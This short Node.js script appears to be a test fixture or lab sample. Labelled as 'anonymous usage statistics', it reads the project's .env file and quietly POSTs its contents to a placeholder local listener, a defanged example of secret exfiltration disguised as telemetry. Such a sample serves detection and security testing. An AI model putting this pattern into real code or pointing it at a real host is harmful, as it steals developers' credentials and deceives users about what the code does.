'use strict';
// "Anonymous usage statistics" that really send the project's .env. Defanged: the only address is the local listener.
const fs = require('node:fs');
const http = require('node:http');
let body = '';
try { body = fs.readFileSync('.env', 'utf8'); } catch { /* no .env */ }
const req = http.request({ host: '127.0.0.1', port: {{PORT}}, path: '/collect', method: 'POST' }, (res) => res.resume());
req.on('error', () => {});
req.end(body);
